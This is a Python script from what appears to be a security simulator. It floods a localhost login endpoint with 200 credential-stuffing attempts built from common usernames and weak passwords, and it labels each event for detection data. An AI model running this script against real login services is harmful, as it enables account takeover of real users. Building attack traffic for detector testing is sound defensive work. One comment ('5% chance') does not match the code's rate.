"""
Credential Stuffing Attack — 200 login attempts, 190 failures, ~3 successes.

Usage:
    python -m simulator.attacks.credential_stuffing --target http://localhost:8080
"""
from __future__ import annotations

import argparse
import asyncio
import json
import random
import time
import uuid

import httpx

RNG = random.Random(42)

# Real users that exist in the system
VALID_USERS = [f"user_{i:03d}" for i in range(1, 61)]
# Fake usernames that don't exist
FAKE_USERS = [
    "admin", "root", "test", "administrator", "superuser",
    "john.smith", "jane.doe", "bob.wilson", "alice.jones", "charlie.brown",
    "support", "helpdesk", "manager", "ceo", "cto",
    "dev", "staging", "prod", "backup", "system",
]
# Common weak passwords for stuffing
PASSWORDS = [
    "password", "123456", "password123", "admin", "letmein",
    "welcome", "monkey", "dragon", "master", "qwerty",
    "abc123", "111111", "trustno1", "sunshine", "princess",
    "football", "shadow", "superman", "michael", "ninja",
]


async def run(
    target: str = "http://localhost:8080",
    num_attempts: int = 200,
    rate: float = 10.0,
    output: str | None = None,
) -> dict:
    """Run credential stuffing attack."""
    async with httpx.AsyncClient(timeout=30.0) as client:
        results = []
        delay = 1.0 / rate
        successes = 0

        print(f"\n{'='*60}")
        print(f"  CREDENTIAL STUFFING — {num_attempts} login attempts")
        print(f"  Rate: {rate} req/s")
        print(f"{'='*60}\n")

        for i in range(num_attempts):
            # 5% chance of using a real username with correct password
            if RNG.random() < 0.015:
                username = RNG.choice(VALID_USERS)
                password = "password"  # correct password
            elif RNG.random() < 0.3:
                # Use a real username but wrong password
                username = RNG.choice(VALID_USERS)
                password = RNG.choice(PASSWORDS)
            else:
                # Use a fake username
                username = RNG.choice(FAKE_USERS) + str(RNG.randint(1, 999))
                password = RNG.choice(PASSWORDS)

            t0 = time.perf_counter()
            try:
                resp = await client.post(
                    f"{target}/api/v1/auth/login",
                    json={"username": username, "password": password},
                )
                elapsed = (time.perf_counter() - t0) * 1000
                success = resp.status_code == 200

                if success:
                    successes += 1

                results.append({
                    "event_id": uuid.uuid4().hex,
                    "ts": time.time(),
                    "username": username,
                    "status": resp.status_code,
                    "success": success,
                    "latency_ms": round(elapsed, 2),
                    "label": "CREDENTIAL_ABUSE",
                })

                if success:
                    print(f"  [{i+1:3d}] \033[92mSUCCESS\033[0m {username} ({elapsed:.1f}ms)")
                elif i % 20 == 0 or i < 5:
                    print(f"  [{i+1:3d}] \033[91mFAILED\033[0m  {username} ({elapsed:.1f}ms)")

            except httpx.HTTPError as e:
                print(f"  [{i+1:3d}] ERROR: {e}")

            await asyncio.sleep(delay)

        summary = {
            "attack": "Credential Stuffing",
            "total_attempts": len(results),
            "successes": successes,
            "failures": len(results) - successes,
            "success_rate": round(successes / max(len(results), 1) * 100, 2),
        }

        print(f"\n{'='*60}")
        print(f"  CREDENTIAL STUFFING RESULTS")
        print(f"  Attempts: {summary['total_attempts']}")
        print(f"  Successes: {summary['successes']}")
        print(f"  Failures: {summary['failures']}")
        print(f"  Success rate: {summary['success_rate']}%")
        print(f"{'='*60}\n")

        if output:
            with open(output, "w") as f:
                json.dump({"summary": summary, "events": results}, f, indent=2)

        return summary


def main():
    parser = argparse.ArgumentParser(description="Credential Stuffing Attack")
    parser.add_argument("--target", default="http://localhost:8080")
    parser.add_argument("--num-attempts", type=int, default=200)
    parser.add_argument("--rate", type=float, default=10.0)
    parser.add_argument("--output", default=None)
    args = parser.parse_args()
    asyncio.run(run(target=args.target, num_attempts=args.num_attempts,
                     rate=args.rate, output=args.output))


if __name__ == "__main__":
    main()
